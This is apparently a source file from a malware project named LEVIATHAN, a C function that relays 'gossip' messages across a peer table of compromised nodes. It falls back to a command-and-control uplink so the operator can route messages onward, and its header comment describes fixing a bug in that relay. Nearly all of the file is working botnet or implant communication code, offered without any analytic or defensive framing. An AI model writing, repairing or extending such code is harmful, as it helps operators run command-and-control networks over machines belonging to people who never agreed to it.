/*
 * LEVIATHAN — SWARM GOSSIP
 *
 * BUG FIX: the original lv_swarm_gossip iterated peer_count but always
 * called lv_c2_send(data, len) — sending the same plaintext to the SAME
 * upstream C2 N times, never to the peer address. This is the "send N
 * copies to ourselves" bug noted in the network architecture doc.
 *
 * New behaviour uses the network.h peer table (g_net_peers[]) — for
 * each peer we address it via lv_connect_protocol on its
 * preferred_proto. The payload is wrapped in a NMT_GOSSIP NetMsg so
 * the recipient can deduplicate via msg.seq.
 */

#include "../include/leviathan.h"
#include "../include/network.h"

extern int     lv_connect_protocol(Protocol proto, u8 *data, u32 len);
extern u32     lv_netmsg_build(NetMsg *out, u16 type,
                              const u8 *payload, u32 plen, u16 flags);

void lv_swarm_gossip(u8 *data, u32 len)
{
    NetMsg msg;
    u8     buf[NET_MAX_MSG];
    u32    env_len, i;
    int    sent_any = 0;

    if (!data || len == 0 || len > sizeof(msg.payload)) return;

    env_len = lv_netmsg_build(&msg, NMT_GOSSIP, data, len,
                              NET_FLAG_BROADCAST);
    if (!env_len) return;

    if (env_len > sizeof(buf)) env_len = sizeof(buf);
    memcpy(buf, &msg, env_len);

    for (i = 0; i < g_net_peer_count; i++) {
        Protocol p = (Protocol)g_net_peers[i].preferred_proto;
        if (!p) continue;
        if (lv_connect_protocol(p, buf, env_len) > 0) {
            g_net_peers[i].last_seen = GetTickCount64();
            sent_any = 1;
        }
    }

    /* If no peer-specific paths succeeded, fall back to the generic
     * C2 uplink so the operator side can route the gossip onward. */
    if (!sent_any) {
        extern int lv_c2_send(u8 *data, u32 len);
        lv_c2_send(buf, env_len);
    }
}
